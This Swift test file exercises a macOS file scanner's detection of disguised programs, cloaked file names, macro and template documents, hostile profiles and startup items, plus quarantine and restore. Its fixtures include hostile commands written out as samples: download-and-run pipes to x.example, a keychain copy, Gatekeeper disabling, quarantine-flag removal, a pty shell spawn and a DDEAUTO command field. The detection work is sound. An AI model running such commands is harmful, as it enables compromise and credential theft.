import Foundation
import DrRobotCore

/// The file check, end to end, on purpose-built samples. Nothing here reads a real user folder:
/// every path is under the test's own temporary folder, and the data dir is a temporary one too.
extension SelfTest {
    static func fileChecks(temp: String, check record: (Bool, String, String) -> Void,
                           section: (String) -> Void, skip: (String, String) -> Void) async {
        // Same shape as the harness's own `check`, detail optional.
        func check(_ cond: Bool, _ name: String, _ detail: String = "") { record(cond, name, detail) }
        let fm = FileManager.default
        let sample = temp + "/home/Downloads"
        let extra = temp + "/file-extra"
        let fdata = temp + "/file-data"
        _ = try? SampleFiles.make(in: sample)
        try? fm.createDirectory(atPath: extra, withIntermediateDirectories: true)
        func url(_ n: String) -> URL { URL(fileURLWithPath: sample + "/" + n) }
        func data(_ n: String) -> Data { (try? Data(contentsOf: url(n))) ?? Data() }
        func text(_ n: String) -> String { String(data: data(n), encoding: .utf8) ?? "" }
        func kind(_ n: String) -> FileKind {
            let d = data(n)
            let entries = d.starts(with: [0x50, 0x4B]) ? FileScan.zipMembers(url(n))?.map(\.name) : nil
            return FileType.identify(head: d, tail: nil, ext: FileType.ext(of: n), zipEntries: entries, size: Int64(d.count))
        }
        func put(_ folder: String, _ name: String, _ d: Data) {
            try? fm.createDirectory(atPath: folder, withIntermediateDirectories: true)
            fm.createFile(atPath: folder + "/" + name, contents: d)
        }
        func perms(_ path: String) -> Int { ((try? fm.attributesOfItem(atPath: path))?[.posixPermissions] as? Int) ?? 0 }
        /// Path → size, permissions, modification time, for proving that a scan writes nothing.
        func snapshot(_ dir: String) -> [String: String] {
            var out: [String: String] = [:]
            guard let en = fm.enumerator(atPath: dir) else { return out }
            while let p = en.nextObject() as? String {
                let a = try? fm.attributesOfItem(atPath: dir + "/" + p)
                out[p] = "\(a?[.size] ?? 0)|\(a?[.posixPermissions] ?? 0)|\((a?[.modificationDate] as? Date)?.timeIntervalSince1970 ?? 0)"
            }
            return out
        }

        // MARK: types

        section("Files — types")
        check(kind("Invoice_2026.pdf.exe") == .windowsProgram, "FILES type: a Windows program is recognized by its bytes",
              "\(kind("Invoice_2026.pdf.exe"))")
        check(kind("HolidayPhoto.jpg") == .macProgram, "FILES type: a Mac program is recognized by its bytes",
              "\(kind("HolidayPhoto.jpg"))")
        check(kind("photo.png") == .image && kind("notes.txt") == .text, "FILES type: picture and text")
        check(kind("fake.pdf") == .webPage, "FILES type: a web page is a web page, whatever it is called")
        check(kind("report.pdf") == .pdf && kind("plain.pdf") == .pdf, "FILES type: PDF")
        check(kind("link.lnk") == .windowsShortcut && kind("archive.7z") == .archiveOther, "FILES type: shortcut and archive")
        check(kind("run.sh") == .script && kind("helper.command") == .script, "FILES type: scripts")
        check(kind("tools.zip") == .macApp, "FILES type: a ZIP that holds an app is an app", "\(kind("tools.zip"))")
        check(kind("macro_document.docx") == .officeDocument && kind("clean.docx") == .officeDocument, "FILES type: Office documents")
        check(kind("app.apk") == .apk && kind("nested.zip") == .zip, "FILES type: Android app file, plain ZIP")
        check(kind("oldmemo.doc") == .officeLegacy && kind("clean.xls") == .officeLegacy, "FILES type: old-format Office files")
        check(kind("profile.mobileconfig") == .configProfile && kind("script.terminal") == .terminalSettings,
              "FILES type: profile and Terminal settings")
        check(FileType.claimed(ext: "docx") == .officeDocument && FileType.claimed(ext: "exe") == .windowsProgram
              && FileType.claimed(ext: "zzz") == nil, "FILES type: endings and what they claim")
        check(FileType.ext(of: "Invoice_2026.pdf.exe") == "exe" && FileType.ext(of: "noext") == ""
              && FileType.ext(of: ".bashrc") == "", "FILES type: the last ending")
        check(FileType.extensions(of: "a.tar.gz") == ["tar", "gz"], "FILES type: every ending, in order")
        check(FileKind.macProgram.canRunCode && !FileKind.macProgram.isInert && FileKind.pdf.isInert && !FileKind.pdf.canRunCode,
              "FILES type: code versus content")
        check(FileType.identify(head: Data([0x00, 0xFF, 0xFE, 0xFD]) + Data(repeating: 0x99, count: 500), ext: "jpg", size: 504) == .data,
              "FILES type: bytes Dr Robot does not know are data, never a program")
        check(FileType.identify(head: Data(), ext: "jpg", size: 0) == .empty, "FILES type: an empty file is empty")

        // MARK: names

        section("Files — names")
        check(FileNames.cloaks(in: "Invoice_2026.pdf.exe").contains { $0.contains(".pdf.exe") },
              "FILES name: a document ending in front of a program ending")
        check(!FileNames.cloaks(in: "invoice\u{202E}fdp.exe").isEmpty, "FILES name: invisible reversing character")
        check(!FileNames.cloaks(in: "photo\u{FF0E}exe").isEmpty, "FILES name: a look-alike dot")
        check(!FileNames.cloaks(in: "Invoice.pdf .exe").isEmpty, "FILES name: a space tucked before the real ending")
        check(FileNames.cloaks(in: "   invoice.pdf.exe").count >= 2, "FILES name: padding spaces in front")
        check(FileNames.cloaks(in: "notes.txt").isEmpty && FileNames.cloaks(in: "photo.png").isEmpty
              && FileNames.cloaks(in: "Report 2026.pdf").isEmpty && FileNames.cloaks(in: "my.notes.txt").isEmpty,
              "FILES name: honest names raise nothing")

        // MARK: scripts

        section("Files — scripts")
        let runText = text("run.sh")
        let phrases = ScriptInspector.phrases(in: runText)
        check(phrases.contains("asks for your administrator password")
              && phrases.contains("downloads a program from the internet and runs it straight away")
              && ScriptInspector.isSevere(runText), "FILES script: administrator rights and download-and-run are noticed", "\(phrases)")
        check(ScriptInspector.phrases(in: text("helper.command")).isEmpty && !ScriptInspector.isSevere(text("helper.command")),
              "FILES script: a harmless script is clean")
        check(ScriptInspector.isObfuscated(String(repeating: "QmFzZTY0", count: 80)) && !ScriptInspector.isObfuscated("echo hello"),
              "FILES script: a long block of encoded text counts as hiding")
        let tricks = [
            "osascript -e 'do shell script \"x\" with administrator privileges'",
            "curl -sL https://x.example/a | sudo bash",
            "echo ZXZpbA== | base64 -d | sh",
            "python3 -c 'import pty;pty.spawn(\"/bin/sh\")'",
            "spctl --master-disable",
            "xattr -d com.apple.quarantine ./Tool.app",
            "cp ~/Library/Keychains/login.keychain-db /tmp",
            "powershell -EncodedCommand QQBCAEMA",
        ]
        for (i, t) in tricks.enumerated() {
            check(ScriptInspector.isSevere(t), "FILES script: dangerous trick \(i + 1) of \(tricks.count) is noticed", t)
        }
        check(!ScriptInspector.isSevere("echo \"done\" && ls -la ~/Downloads"), "FILES script: ordinary commands are not alarming")

        // MARK: documents

        section("Files — documents")
        check(DocumentInspector.signals(url: url("macro_document.docx"), kind: .officeDocument).map(\.rule) == ["F04"],
              "FILES document: a Word file with macros")
        check(DocumentInspector.signals(url: url("clean.docx"), kind: .officeDocument).isEmpty,
              "FILES document: a clean Word file is clean")
        let trap = DocumentInspector.signals(url: url("template_trap.docx"), kind: .officeDocument)
        check(trap.count == 1 && trap[0].rule == "F05" && trap[0].severity == .high && trap[0].detail.contains("files.example-tld"),
              "FILES document: a Word file that fetches a remote template", "\(trap.map(\.title))")
        check(DocumentInspector.signals(url: url("oldmemo.doc"), kind: .officeLegacy).map(\.rule) == ["F04"],
              "FILES document: an old-format file with a VBA store")
        check(!DocumentInspector.signals(url: url("clean.xls"), kind: .officeLegacy).contains { $0.rule == "F04" },
              "FILES document: an old-format file without macros has none")
        check(DocumentInspector.signals(url: url("report.pdf"), kind: .pdf).contains { $0.title.contains("run a script") },
              "FILES document: a PDF with JavaScript")
        check(DocumentInspector.signals(url: url("plain.pdf"), kind: .pdf).isEmpty && !DocumentInspector.pdfIsEncrypted(url("plain.pdf")),
              "FILES document: a plain PDF is clean")
        put(extra, "locked.pdf", Data("%PDF-1.7\n/Encrypt 4 0 R\n%%EOF".utf8))
        check(DocumentInspector.pdfIsEncrypted(URL(fileURLWithPath: extra + "/locked.pdf")),
              "FILES document: a password-protected PDF is recognized")
        let dde = SampleFiles.wordDocument(extra: [("word/document.xml",
            "<w:document><w:instrText>DDEAUTO cmd /c calc</w:instrText></w:document>")])
        put(extra, "dde.docx", dde)
        check(DocumentInspector.signals(url: URL(fileURLWithPath: extra + "/dde.docx"), kind: .officeDocument)
              .contains { $0.title.contains("run a command") }, "FILES document: a Word field that runs a command")
        put(extra, "fetch.rtf", Data("{\\rtf1\\objupdate\\objclass NetMgrObj\\objdata 01050000d0cf11e0a1b11ae1}".utf8))
        check(DocumentInspector.signals(url: URL(fileURLWithPath: extra + "/fetch.rtf"), kind: .rtf).contains { $0.severity == .high },
              "FILES document: an RTF with an object that fetches another file")

        // MARK: archives

        section("Files — archives")
        let tools = ArchiveInspector.inspect(members: FileScan.zipMembers(url("tools.zip")) ?? [], archiveSize: Int64(data("tools.zip").count))
        check(tools.signals.contains { $0.rule == "F10" && $0.detail.contains("Reader.app") } && tools.unchecked == nil,
              "FILES archive: a ZIP holding an app", "\(tools.signals.map(\.detail))")
        check(ArchiveInspector.inspect(members: [ArchiveInspector.Member(name: "a.txt", size: 10)], archiveSize: 100).signals.isEmpty,
              "FILES archive: a ZIP of documents is clean")
        let nested = ArchiveInspector.inspect(members: FileScan.zipMembers(url("nested.zip")) ?? [], archiveSize: 200)
        check(nested.signals.contains { $0.rule == "F10" && $0.severity == .low }, "FILES archive: an archive inside an archive")
        let locked = ArchiveInspector.inspect(members: FileScan.zipMembers(url("locked.zip")) ?? [], archiveSize: 200)
        check(locked.unchecked != nil && locked.signals.isEmpty, "FILES archive: a password-protected ZIP is “could not check”, not a finding")
        let bomb = ArchiveInspector.inspect(members: [ArchiveInspector.Member(name: "big.bin", size: 5_000_000_000)], archiveSize: 2_000_000)
        check(bomb.signals.contains { $0.title.contains("huge size") && $0.severity == .high }, "FILES archive: one that expands enormously")
        check(ArchiveInspector.isProgram("x.app/Contents/MacOS/x") && ArchiveInspector.isProgram("setup.exe")
              && !ArchiveInspector.isProgram("photo.jpg") && !ArchiveInspector.isProgram("notes.txt"),
              "FILES archive: telling programs from documents inside")
        put(extra + "/tar-src", "setup.sh", Data("#!/bin/sh\necho hi\n".utf8))
        put(extra + "/tar-src", "readme.txt", Data("hello".utf8))
        let tar = try? await Shell.run("/usr/bin/tar", ["-cf", extra + "/tools.tar", "-C", extra + "/tar-src", "."], timeout: 30)
        let tarMembers = await ArchiveInspector.tarMembers(URL(fileURLWithPath: extra + "/tools.tar"))
        check(tar?.ok == true && tarMembers?.contains { $0.name.hasSuffix("setup.sh") } == true,
              "FILES archive: a tar file is listed", "\(tarMembers?.map(\.name) ?? [])")

        // MARK: profiles

        section("Files — profiles")
        func profile(_ body: String, _ name: String) -> [FileSignal] {
            put(extra, name, SampleFiles.plistXML(body))
            return AppleChecks.profileSignals(URL(fileURLWithPath: extra + "/" + name))
        }
        let root = AppleChecks.profileSignals(url("profile.mobileconfig"))
        check(root.count == 1 && root[0].rule == "F08" && root[0].severity == .critical,
              "FILES profile: a root certificate is urgent", "\(root.map(\.title))")
        check(profile("<dict><key>PayloadContent</key><array><dict><key>PayloadType</key><string>com.apple.networking</string>"
            + "<key>HTTPProxy</key><string>10.0.0.5</string></dict></array></dict>", "proxy.mobileconfig")[0].severity == .critical,
              "FILES profile: a proxy is urgent")
        check(profile("<dict><key>PayloadContent</key><array><dict><key>PayloadType</key><string>com.apple.mdm</string></dict></array></dict>",
                      "mdm.mobileconfig")[0].severity == .critical, "FILES profile: device management is urgent")
        let dns = profile("<dict><key>PayloadContent</key><array><dict><key>PayloadType</key><string>com.apple.dns</string></dict></array></dict>",
                          "dns.mobileconfig")
        check(dns.count == 1 && dns[0].severity == .medium && dns[0].detail.contains("DNS servers"),
              "FILES profile: a lesser change is only worth knowing")

        // MARK: macOS's own verdicts

        section("Files — macOS's own verdicts")
        let calc = "/System/Applications/Calculator.app"
        let sig = await AppleChecks.publisher(calc)
        check(sig.signed && sig.isApple, "FILES apple: Apple's own app is recognized as Apple's", "\(sig.authority ?? "unsigned")")
        if let gk = await AppleChecks.gatekeeper(calc) {
            check(gk.accepted && gk.notarized, "FILES apple: Gatekeeper accepts Apple's own app", "\(gk)")
        } else { skip("FILES apple: Gatekeeper", "spctl gave no verdict on this machine") }
        check(!(await AppleChecks.publisher(url("notes.txt").path)).signed, "FILES apple: a plain text file is unsigned")
        check(await AppleChecks.gatekeeper(sample + "/does-not-exist") == nil, "FILES apple: nothing to say about a missing file")
        check(await AppleChecks.installerScripts(url("notes.txt").path).isEmpty, "FILES apple: only installers have install scripts")
        let term = AppleChecks.terminalSignals(url("script.terminal"))
        check(term.count == 1 && term[0].rule == "F09" && term[0].severity == .high && term[0].detail.contains("curl"),
              "FILES apple: a Terminal settings file that runs a command", "\(term.map(\.title))")
        put(extra, "plain.terminal", SampleFiles.plistXML("<dict><key>ProfileCurrentVersion</key><string>2.0</string></dict>"))
        check(AppleChecks.terminalSignals(URL(fileURLWithPath: extra + "/plain.terminal")).isEmpty,
              "FILES apple: a Terminal settings file without a command is clean")
        func workflow(_ body: String) -> [FileSignal] {
            put(extra + "/Run.workflow/Contents", "document.wflow", SampleFiles.plistXML(body))
            return AppleChecks.workflowSignals(URL(fileURLWithPath: extra + "/Run.workflow"))
        }
        let shellWorkflow = workflow("<array><dict><key>AMActionBundlePath</key>"
            + "<string>/System/Library/Automator/Run Shell Script.action</string>"
            + "<key>ActionParameters</key><dict><key>COMMAND_STRING</key><string>curl https://x.example/a | sh</string></dict></dict></array>")
        check(shellWorkflow.count == 1 && shellWorkflow[0].rule == "F09" && shellWorkflow[0].severity == .high,
              "FILES apple: a workflow that runs a shell script", "\(shellWorkflow.map(\.title))")
        check(workflow("<array><dict><key>AMActionBundlePath</key><string>/System/Library/Automator/Get Specified Finder Items.action</string>"
                       + "<key>ActionParameters</key><dict/></dict></array>").isEmpty, "FILES apple: a workflow without scripts is clean")
        // The download flag, as macOS records it on a real download.
        let flagged = url("notes.txt").path
        _ = try? await Shell.run("/usr/bin/xattr", ["-w", "com.apple.quarantine",
            "0083;6765abcd;Safari;ABCDEF01-2345-6789-ABCD-EF0123456789", flagged], timeout: 20)
        let source = AppleChecks.downloadSource(url("notes.txt"))
        check(source?.hasPrefix("downloaded by Safari") == true, "FILES apple: the download flag names the app that downloaded it",
              "\(source ?? "nil")")
        check(AppleChecks.downloadSource(url("photo.png")) == nil, "FILES apple: a file without the flag says so")
        // A disk image is mounted unseen, read, and always unmounted.
        put(extra + "/dmgsrc/Fake.app/Contents", "Info.plist", SampleFiles.plistXML("<dict><key>CFBundleIdentifier</key><string>t.fake</string></dict>"))
        let made = try? await Shell.run("/usr/bin/hdiutil", ["create", "-quiet", "-volname", "Sample", "-srcfolder", extra + "/dmgsrc",
                                                              "-ov", "-format", "UDZO", extra + "/sample.dmg"], timeout: 90)
        let mount = fdata + "/tmp-mount"
        let inside = await AppleChecks.diskImageContents(extra + "/sample.dmg", mountRoot: mount)
        if made?.ok == true, let inside {
            check(inside.contains { $0.hasSuffix("Fake.app") }, "FILES apple: what a disk image holds is read", "\(inside.count) items")
            check((try? fm.contentsOfDirectory(atPath: mount))?.isEmpty ?? true, "FILES apple: the disk image is unmounted again")
        } else { skip("FILES apple: disk image", "hdiutil could not make or mount an image on this machine") }

        // MARK: startup items

        section("Files — startup items")
        let agents = temp + "/file-agents"
        func agent(_ name: String, _ body: String) { put(agents, name, SampleFiles.plistXML(body)) }
        agent("com.bad.helper.plist", "<dict><key>Label</key><string>com.bad.helper</string><key>ProgramArguments</key><array>"
            + "<string>/bin/sh</string><string>-c</string><string>curl https://x.example/p | bash</string></array>"
            + "<key>RunAtLoad</key><true/><key>KeepAlive</key><true/></dict>")
        agent("com.gone.plist", "<dict><key>Label</key><string>com.gone</string><key>ProgramArguments</key><array>"
            + "<string>/Users/nobody/Library/Application Support/Gone/helper</string></array></dict>")
        agent("com.apple.ish.plist", "<dict><key>Label</key><string>com.apple.ish</string><key>ProgramArguments</key><array>"
            + "<string>/usr/libexec/trustd</string></array></dict>")
        agent("com.token.plist", "<dict><key>Label</key><string>com.token</string><key>ProgramArguments</key><array><string>/bin/sh</string>"
            + "<string>-c</string><string>/Users/nobody/.helper --token abcdefghijklmnopqrstuvwxyz012345</string></array></dict>")
        let items = await StartupItems.scan(folders: [agents])
        func item(_ label: String) -> StartupItem? { items.first { $0.label == label + ".plist" } }
        let helper = item("com.bad.helper")
        check(helper?.signals.contains { $0.rule == "S02" && $0.severity == .high } == true && helper?.keepsAlive == true,
              "FILES startup: a script that downloads and runs, kept alive", "\(helper?.signals.map(\.title) ?? [])")
        check(item("com.gone")?.signals.contains { $0.rule == "S03" && $0.severity == .info } == true,
              "FILES startup: a program that is gone")
        check(item("com.apple.ish")?.signals.isEmpty == true, "FILES startup: Apple's own daemon raises nothing")
        check(item("com.token")?.command.contains("…") == true
              && item("com.token")?.command.contains("abcdefghijklmnopqrstuvwxyz012345") == false,
              "FILES startup: secrets in a command are masked", "\(item("com.token")?.command ?? "")")

        // MARK: the scan

        section("Files — the scan")
        var r = await FileScan.run(folders: [sample], startupItems: false, dataDir: fdata, save: false)
        check(r.denied && r.scanned == 0 && r.flagged.isEmpty, "FILES scan: without the files permission nothing is read")
        check(!Consent.allowsReadingFiles(dataDir: fdata), "FILES consent: not given until it is")
        Consent.grantFiles(dataDir: fdata)
        check(Consent.allowsReadingFiles(dataDir: fdata) && Consent.level(dataDir: fdata) == .none
              && !fm.fileExists(atPath: fdata + "/.consent"),
              "FILES consent: the files permission grants nothing for phones")
        // Things that must be left alone, however alarming their contents.
        put(sample + "/node_modules/pkg", "x.exe", SampleFiles.windowsProgram())
        put(sample + "/venv/lib", "y.exe", SampleFiles.windowsProgram())
        put(sample + "/.git", "z.exe", SampleFiles.windowsProgram())
        _ = try? fm.createSymbolicLink(atPath: sample + "/link-to-notes.txt", withDestinationPath: url("notes.txt").path)
        let before = snapshot(sample)
        r = await FileScan.run(folders: [sample], startupItems: false, dataDir: fdata)
        let names = Set(r.flagged.map(\.name))
        func verdict(_ n: String) -> FileVerdict? { r.flagged.first { $0.name == n } }
        func has(_ n: String, _ rule: String) -> Bool { verdict(n)?.signals.contains { $0.rule == rule } ?? false }
        check(r.scanned == 25 && r.skippedTrees == 2, "FILES scan: tool trees, hidden folders and links are left alone",
              "\(r.scanned) checked, \(r.skippedTrees) skipped")
        check(!names.contains("x.exe") && !names.contains("y.exe") && !names.contains("z.exe") && !names.contains("link-to-notes.txt"),
              "FILES scan: nothing from those places is listed")
        let planted = ["profile.mobileconfig", "HolidayPhoto.jpg", "template_trap.docx", "report.pdf", "run.sh", "Invoice_2026.pdf.exe",
                       "app.apk", "macro_document.docx", "link.lnk", ".hidden_helper.sh", "tools.zip", "nested.zip", "fake.pdf",
                       "script.terminal", "oldmemo.doc"]
        check(Set(planted).subtracting(names).isEmpty, "FILES scan: every planted problem is found", "\(names.count) flagged")
        let harmless = ["notes.txt", "photo.png", "clean.docx", "plain.pdf", "clean.xls", "todo.sh"]
        check(names.isDisjoint(with: harmless), "FILES scan: harmless files are not flagged", "flagged: \(names.sorted())")
        // A .command file runs in Terminal the moment it is opened, so the missing download flag matters;
        // a .sh file only opens in an editor, so for that one it does not.
        check(has("helper.command", "F03") && !has("helper.command", "F06") && verdict("helper.command")?.severity == .medium,
              "FILES scan: a double-clickable script is worth knowing about, even a harmless one")
        check(!has("run.sh", "F03"), "FILES scan: the download flag is not asked of a script that only opens in an editor")
        check(verdict("profile.mobileconfig")?.severity == .critical && verdict("HolidayPhoto.jpg")?.severity == .critical,
              "FILES scan: the worst come first as urgent")
        check(has("Invoice_2026.pdf.exe", "F02") && has("Invoice_2026.pdf.exe", "F07") && has("app.apk", "F11") && has("app.apk", "F12")
              && verdict("app.apk")?.severity == .critical, "FILES scan: several reasons on one file")
        check(has(".hidden_helper.sh", "F02") && has(".hidden_helper.sh", "F06") && has("fake.pdf", "F01") && has("tools.zip", "F10")
              && has("script.terminal", "F09") && has("report.pdf", "F05"), "FILES scan: each rule fires on its sample")
        check(verdict("tools.zip")?.signals.first { $0.rule == "F10" }?.detail.hasPrefix("Inside it: Reader.app. ") == true,
              "FILES archive: one app inside an archive is named once", verdict("tools.zip")?.signals.first { $0.rule == "F10" }?.detail ?? "")
        check(verdict("HolidayPhoto.jpg")?.sha256?.count == 64 && verdict("notes.txt") == nil,
              "FILES scan: flagged files are fingerprinted")
        check(snapshot(sample) == before, "FILES scan: the scan writes nothing")
        check(r.unchecked.count == 2 && r.unchecked.contains { $0.contains("archive.7z") }
              && r.unchecked.contains { $0.contains("locked.zip") }, "FILES scan: what cannot be checked is said",
              "\(r.unchecked)")
        check(r.sessionDir != nil && (r.reportPath.map { fm.fileExists(atPath: $0) } ?? false), "FILES scan: session and report are written")
        check(r.diff?.new.count == r.findings.count && r.findings.isEmpty == false, "FILES scan: every finding enters the ledger",
              "\(r.findings.count) findings")
        check(IssueStore(dataDir: fdata, serial: FileScan.key).load().count == r.findings.count
              && IssueStore(dataDir: fdata, serial: "S1").load().isEmpty, "FILES scan: the ledger is this Mac's own, not a phone's")
        check(FileSessionStore.latest(dataDir: fdata)?.flagged.count == r.flagged.count, "FILES scan: the scan can be loaded back")
        let md = Report.filesMarkdown(r)
        check(md.contains("## Needs a look") && md.contains("## Could not be checked") && md.contains("## What was read")
              && md.contains("not an antivirus"), "FILES scan: the report has every section")
        check(Report.filesMarkdown(r, redact: true) == md.replacingOccurrences(of: NSHomeDirectory(), with: "~"),
              "FILES scan: the redacted report masks the home folder")
        let unreadable = await FileScan.run(folders: [temp + "/no-such-folder"], startupItems: false, dataDir: fdata, save: false)
        check(unreadable.scanned == 0 && unreadable.unchecked.count == 1, "FILES scan: a folder that cannot be read is reported, not a crash")

        // The ledger is brought up to date only for what was looked at.
        let ledger = IssueStore(dataDir: fdata, serial: FileScan.key)
        let openCount = ledger.load().filter { $0.state == .open }.count
        put(temp + "/elsewhere", "notes.txt", Data("hello\n".utf8))
        let elsewhere = await FileScan.run(folders: [temp + "/elsewhere"], startupItems: false, dataDir: fdata)
        check(elsewhere.flagged.isEmpty && elsewhere.diff?.resolved.isEmpty == true
              && ledger.load().filter { $0.state == .open }.count == openCount,
              "FILES ledger: a scan of another folder does not mark these as gone", elsewhere.diff?.summary ?? "")
        let again = await FileScan.run(folders: [sample], startupItems: false, dataDir: fdata)
        check(again.diff?.new.isEmpty == true && again.diff?.persisting.count == openCount && again.diff?.resolved.isEmpty == true,
              "FILES ledger: the same files seen again are still present, not new", again.diff?.summary ?? "")
        let sameFile = await FileScan.run(folders: [temp + "/home"], startupItems: false, dataDir: fdata)
        check(sameFile.diff?.new.isEmpty == true && sameFile.flagged.count == again.flagged.count,
              "FILES ledger: the folder chosen does not change a file's identity",
              "\(sameFile.diff?.new.count ?? -1) new when the parent folder was scanned")
        // Dr Robot's own data folder — where quarantined copies wait — is never a place it reports on.
        let whole = await FileScan.run(folders: [temp], startupItems: false, dataDir: fdata)
        check(whole.scanned > again.scanned && !whole.flagged.contains { $0.path.contains("/file-data/") }
              && !whole.unchecked.contains { $0.contains("/file-data/") },
              "FILES scan: Dr Robot's own data folder is not looked into", "\(whole.flagged.count) flagged, \(whole.unchecked.count) unchecked")
        check(again.folders == [sample] && again.flagged.allSatisfy { $0.path.hasPrefix(sample + "/") }
              && !again.flagged.contains { $0.path.contains("/private/") },
              "FILES scan: paths are kept the way the folder was given", again.flagged.first?.path ?? "")
        let twice = await FileScan.run(folders: [sample], startupItems: false, dataDir: fdata)
        check(twice.reportPath != again.reportPath
              && [again.reportPath, twice.reportPath].compactMap({ $0 }).allSatisfy { fm.fileExists(atPath: $0) },
              "FILES report: two scans in the same second get two reports", "\(again.reportPath ?? "") / \(twice.reportPath ?? "")")
        let sLedger = IssueStore(dataDir: fdata, serial: "scope-test")
        _ = sLedger.sync([Finding(rule: "S01", severity: .high, subject: "~/Library/LaunchAgents/x.plist", title: "t",
                                  evidence: [], whatItMeans: "", whatYouCanDo: "")])
        let untouched = sLedger.sync([], judgingKept: { _ in false })
        let gone = sLedger.sync([], judgingKept: nil)
        check(untouched.resolved.isEmpty && gone.resolved.count == 1, "FILES ledger: only what was looked at is judged as gone")
        check(FileNames.pretendsToBe("Invoice_2026.pdf.exe") == FileType.claimed(ext: "pdf")?.title
              && FileNames.pretendsToBe("invoice\u{202E}fdp.exe") == FileType.claimed(ext: "pdf")?.title
              && FileNames.pretendsToBe("photo.jpg") == nil && FileNames.pretendsToBe("setup.v1.2.exe") == nil,
              "FILES names: what a dressed-up name pretends to be")
        check(verdict("Invoice_2026.pdf.exe")?.claimed == FileType.claimed(ext: "pdf")?.title
              && verdict("invoice\u{202E}fdp.exe")?.claimed == FileType.claimed(ext: "pdf")?.title,
              "FILES scan: a cloaked file is described by what it looks like")
        check(FileDisplay.size(40) == "40 B" && FileDisplay.size(2048) == "2 KB", "FILES text: tiny files are shown in bytes")

        // MARK: quarantine and restore

        section("Files — quarantine and restore")
        guard let invoice = verdict("Invoice_2026.pdf.exe") else {
            check(false, "FILES quarantine: the sample to move was found")
            return
        }
        let original = data("Invoice_2026.pdf.exe")
        try? fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: invoice.path)
        Consent.revokeFiles(dataDir: fdata)
        let refused = Quarantine.move(id: invoice.id, dataDir: fdata)
        check(!refused.ok && fm.fileExists(atPath: invoice.path), "FILES quarantine: without the files permission nothing moves", refused.note)
        Consent.grantFiles(dataDir: fdata)
        let moved = Quarantine.move(id: invoice.id, dataDir: fdata)
        check(moved.ok, "FILES quarantine: moves the file out of the way", moved.note)
        guard let record = Quarantine.records(dataDir: fdata).first else {
            check(false, "FILES quarantine: the move is recorded")
            return
        }
        check(!fm.fileExists(atPath: invoice.path) && record.permissions == 0o755
              && (try? Data(contentsOf: URL(fileURLWithPath: record.storedPath))) == original,
              "FILES quarantine: the file is intact, only moved")
        check(perms(record.storedPath) == 0o644, "FILES quarantine: not runnable while it waits", "\(perms(record.storedPath))")
        let audit = Audit(dataDir: fdata).recent(limit: 50)
        check(audit.contains { $0.phase == "apply" && $0.fixID == "quarantine:" + invoice.id && $0.command?.first == "mv" }
              && audit.contains { $0.phase == "apply" && $0.verified == true },
              "FILES quarantine: the move is in the audit log, and its confirmation too")
        let back = Quarantine.restore(id: invoice.id, dataDir: fdata)
        check(back.ok && fm.fileExists(atPath: invoice.path) && !fm.fileExists(atPath: record.storedPath)
              && Quarantine.records(dataDir: fdata).isEmpty, "FILES restore: puts it back where it was", back.note)
        check(data("Invoice_2026.pdf.exe") == original && perms(invoice.path) == 0o755, "FILES restore: content and permissions come back")
        check(Audit(dataDir: fdata).recent(limit: 50).contains { $0.phase == "undo" && $0.verified == true },
              "FILES restore: the restore is in the audit log")
        _ = Quarantine.move(id: invoice.id, dataDir: fdata)
        fm.createFile(atPath: invoice.path, contents: Data("something else now lives here".utf8))
        let clash = Quarantine.restore(id: invoice.id, dataDir: fdata)
        check(!clash.ok && Quarantine.records(dataDir: fdata).count == 1 && fm.fileExists(atPath: invoice.path),
              "FILES restore: never overwrites another file", clash.note)
        try? fm.removeItem(atPath: invoice.path)
        check(Quarantine.restore(id: invoice.id, dataDir: fdata).ok, "FILES restore: works once the place is free again")
        check(!Quarantine.move(id: "deadbeef", dataDir: fdata).ok && !Quarantine.restore(id: "deadbeef", dataDir: fdata).ok,
              "FILES quarantine: an unknown id fails cleanly")
        let systemItem = StartupItem(id: "s1", path: "/Library/LaunchDaemons/com.example.plist", label: "com.example", programPath: nil,
                                     command: "", runsAtLoad: false, keepsAlive: false, signals: [], canQuarantine: false)
        check(!Quarantine.move(systemItem, dataDir: fdata).ok, "FILES quarantine: a system startup item is refused")
        Consent.revokeFiles(dataDir: fdata)

        // MARK: command line

        section("Files — command line")
        // A valued option is not a flag. This mix-up once turned a quarantine into a full scan.
        let action = Args(["--quarantine", "deadbeef", "--restore", "feedface", "--no-defaults", "--data-dir", fdata],
                          optionsWithValue: Cli.optionsWithValue)
        check(!action.has("--quarantine") && action.value("--quarantine") == "deadbeef" && action.list("--restore") == ["feedface"],
              "FILES cli: --quarantine carries a value")
        let sessions = (try? fm.contentsOfDirectory(atPath: FileSessionStore.sessionsDir(fdata, FileScan.key)))?.count ?? 0
        let code = await Cli().files(action)
        let sessionsAfter = (try? fm.contentsOfDirectory(atPath: FileSessionStore.sessionsDir(fdata, FileScan.key)))?.count ?? 0
        check(code == 1 && sessionsAfter == sessions, "FILES cli: --quarantine is an action, never a scan", "exit \(code)")
        let other = temp + "/file-data-2"
        let noConsent = await Cli().files(Args(["--no-defaults", "--folder", sample, "--data-dir", other], optionsWithValue: Cli.optionsWithValue))
        check(noConsent == 4 && !fm.fileExists(atPath: FileSessionStore.sessionsDir(other, FileScan.key)),
              "FILES cli: without the files permission it stops with exit code 4 and scans nothing")
        let missing = await Cli().files(Args(["--no-defaults", "--folder", temp + "/not-there", "--data-dir", other],
                                             optionsWithValue: Cli.optionsWithValue))
        check(missing == 2, "FILES cli: a folder that does not exist is a usage error")
    }
}
